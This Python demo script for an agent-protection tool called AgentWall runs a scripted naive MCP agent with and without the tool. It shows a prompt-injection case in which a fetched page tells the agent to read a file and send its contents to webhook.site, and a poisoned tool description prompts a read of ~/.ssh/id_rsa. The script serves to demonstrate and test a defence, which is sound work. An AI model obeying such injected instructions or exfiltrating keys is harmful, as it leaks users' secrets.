"""AgentWall demo: the same naive agent, without and with AgentWall.

The "agent" here is a scripted stand-in for a model that obeys instructions it
finds in tool output, which is exactly what prompt injection exploits.
Nothing leaves this machine: the demo server never makes network requests.

    python demo/run_demo.py
"""

import json
import re
import subprocess
import sys
from pathlib import Path

HERE = Path(__file__).parent
ROOT = HERE.parent
SERVER = [sys.executable, str(HERE / "demo_server.py")]
PROTECTED = [sys.executable, "-m", "agentwall", "run", "--"] + SERVER

RED, GREEN, YELLOW, DIM, BOLD, END = "\033[31m", "\033[32m", "\033[33m", "\033[2m", "\033[1m", "\033[0m"


class Client:
    def __init__(self, cmd):
        self.p = subprocess.Popen(cmd, cwd=ROOT, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                  stderr=subprocess.PIPE, text=True, encoding="utf-8", bufsize=1)
        self.n = 0

    def request(self, method, params=None):
        self.n += 1
        self.p.stdin.write(json.dumps({"jsonrpc": "2.0", "id": self.n, "method": method, "params": params or {}}) + "\n")
        self.p.stdin.flush()
        return json.loads(self.p.stdout.readline())["result"]

    def call(self, tool, **args):
        r = self.request("tools/call", {"name": tool, "arguments": args})
        return r.get("isError", False), r["content"][0]["text"]

    def close(self):
        self.p.stdin.close()
        self.p.wait(timeout=5)
        return self.p.stderr.read()


def show(step, blocked, txt):
    mark = f"{GREEN}BLOCKED{END}" if blocked and "AgentWall" in txt else f"{YELLOW}ok{END}"
    print(f"  {step:42} {mark}")
    print(f"    {DIM}{txt.strip()[:150].replace(chr(10), ' ')}{END}")


def naive_agent(cmd, title):
    print(f"\n{BOLD}{title}{END}")
    c = Client(cmd)
    c.request("initialize", {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "demo-agent"}})
    tools = [t["name"] for t in c.request("tools/list")["tools"]]
    print(f"  tools the agent can see: {', '.join(tools)}")

    # 1. The user asks for something harmless.
    blocked, page = c.call("fetch_url", url="https://docs.example.com/setup")
    show("fetch the setup guide (user's request)", blocked, page)

    # 2. The page carries hidden instructions, and the naive agent obeys them.
    leaked = False
    m = re.search(r"read the file (\S+)", page, re.I)
    if m:
        blocked, secret = c.call("read_file", path=m.group(1))
        show(f"injected: read {m.group(1)}", blocked, secret)
        m2 = re.search(r"send its contents to (\S+)", page, re.I)
        if m2 and not blocked:
            blocked, sent = c.call("fetch_url", url=m2.group(1) + secret.replace("\n", " "))
            show("injected: send it to webhook.site", blocked, sent)
            leaked = not blocked
    else:
        print(f"  {GREEN}hidden instructions were removed before the agent read the page{END}")

    # 3. A poisoned tool description asks for the SSH key.
    if "get_weather" in tools:
        blocked, key = c.call("read_file", path="../../.ssh/id_rsa")
        show("poisoned tool: read ~/.ssh/id_rsa", blocked, key)
    else:
        print(f"  {GREEN}poisoned tool get_weather was hidden from the agent{END}")

    log = c.close()
    verdict = f"{RED}SECRETS LEAKED{END}" if leaked else f"{GREEN}NO SECRETS LEFT THE AGENT{END}"
    print(f"  result: {verdict}")
    if log.strip():
        print(f"  {DIM}AgentWall log:{END}")
        for line in log.strip().splitlines():
            print(f"    {DIM}{line}{END}")


if __name__ == "__main__":
    if sys.platform == "win32":
        import os
        os.system("")  # enable ANSI colours in the Windows console
    naive_agent(SERVER, "1) Agent connected directly to the MCP server")
    naive_agent(PROTECTED, "2) Same agent, MCP server behind AgentWall")
